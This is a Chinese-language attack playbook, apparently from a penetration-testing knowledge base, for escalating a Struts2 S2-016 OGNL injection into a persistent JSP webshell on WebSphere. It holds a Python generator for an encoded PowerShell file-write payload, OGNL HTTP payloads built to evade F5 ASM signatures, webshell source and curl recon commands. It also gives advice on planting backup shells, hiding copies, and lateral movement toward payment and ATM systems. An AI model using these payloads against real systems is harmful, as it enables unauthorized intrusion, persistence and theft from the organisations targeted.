# S2-016 → JSP webshell 持久化 + 落地后侦察

> OGNL 注入原语与 302 Location 回显见 kb#1083 / kb#1084；本文只写「把单行回显升级成可交互 webshell」这一段。

## 0. 为什么不用 java.io 写文件

前置 F5 ASM 的签名规则命中下列关键字即返回固定拦截页（实测 9819B "Solicitud Rechazada"）：

- `java.io.File` / `java.io.RandomAccessFile` / `java.io.PrintWriter` / `java.io.PrintStream`
- `com.opensymphony.*`

绕过思路：OGNL 只负责**起一个 cmd.exe**，真正的文件写入交给 PowerShell 的 .NET 方法
（`[IO.File]::WriteAllBytes`）—— 表达式里只出现
`java.lang.ProcessBuilder` + `java.lang.Process#getInputStream()` + `java.util.Scanner`。

## 1. 生成写盘命令

```python
import base64

JSP = r'''<%@ page import="java.util.*,java.io.*"%><%
String c=request.getParameter("c");
Process p=Runtime.getRuntime().exec(new String[]{"cmd.exe","/c",c});
BufferedReader br=new BufferedReader(new InputStreamReader(p.getInputStream(),"GBK"));
String l=null; while((l=br.readLine())!=null){out.println(l);}%>'''

WEBROOT = r"E:\Profiles\<APP>\installedApps\<CELL>\<APP>_war.ear\<APP>.war"
ps = ("$c=@'\n" + JSP + "\n'@; "
      "[IO.File]::WriteAllBytes('%s\\y.jsp',[Text.Encoding]::UTF8.GetBytes($c))" % WEBROOT)
print(base64.b64encode(ps.encode('utf-16-le')).decode())
```

- 必须 UTF-16LE 再 base64（`-EncodedCommand` 的要求）；
- here-string 的结束标记 `'@` 必须顶格，否则 PowerShell 语法错；
- 路径里反斜杠在 Python 里用 raw string 或双写。

## 2. 写盘

```http
POST /<APP>/login.action HTTP/1.1
Host: <HOST>
Content-Type: application/x-www-form-urlencoded
User-Agent: <BROWSER_UA>

redirect:${new java.util.Scanner(new java.lang.ProcessBuilder({'cmd.exe','/c','powershell -nop -enc <BASE64>'}).start().getInputStream()).nextLine()}=1
```

响应应为 `HTTP/1.1 302`。PowerShell 无回显属正常（写入成功即静默），用原语执行 dir 复核：

```http
redirect:${new java.util.Scanner(new java.lang.ProcessBuilder({'cmd.exe','/c','dir','<WEBROOT>\\y.jsp'}).start().getInputStream()).nextLine()}=1
```

## 3. 交互

```bash
curl -sk --noproxy '*' 'https://<HOST>/<APP>/y.jsp?c=whoami'
# 200 + 进程身份
curl -sk --noproxy '*' 'https://<HOST>/<APP>/y.jsp?c=whoami%20/all'
curl -sk --noproxy '*' 'https://<HOST>/<APP>/y.jsp?c=hostname%20%26%26%20ipconfig%20%26%26%20arp%20-a'
```

建议同时落 3 只不同文件名/参数名的马（如 y.jsp?c= / z.jsp?k= / m.jsp?n=），互为备份；
每只都用一个唯一口令串验证（`echo OK_<x> && hostname`），返回 `OK_<x>` 且主机名一致才算真落地，
避免把缓存页/WAF 伪 200 当成 webshell。

## 4. 权限判定（决定这是 low 还是 critical）

```
whoami /all
```
关注：
- `BUILTIN\Administrators  S-1-5-32-544  Enabled` → 本机管理员，可直接 dump SAM/mimikatz 路线；
- 域业务组（支付/清算/ATM/发卡/票据等）→ 业务系统横向的价值远高于本机 root，
  优先用当前身份直接访问同域兄弟系统的 Web 控制台/共享目录，而不是先提权。

## 5. 离线副本

WebSphere 重部署会擦掉爆炸目录，落马后立刻：

```cmd
copy <WEBROOT>\y.jsp C:\temp\y.jsp
copy <WEBROOT>\y.jsp C:\Users\Public\y.jsp
copy <WEBROOT>\y.jsp E:\temp\y.jsp
```

## 6. 判据表

| 现象 | 结论 |
|---|---|
| GET y.jsp?c=whoami 返回真实身份且随命令变化 | webshell 成立 |
| 返回 200 但内容是应用首页/404 页 | 路径没落在 webroot 或 URL 前缀错 |
| 返回 500 且日志提示编译错误 | JSP 内容被截断或编码坏 |
| 写盘请求返回 302 但 dir 里没有 | 路径猜错 / 无写权限（此时降级为单行命令回显继续侦察） |
| 写盘请求 200 且是 9819B 拦截页 | 表达式命中了 ASM 签名（含 java.io.*），改走 PowerShell 路径 |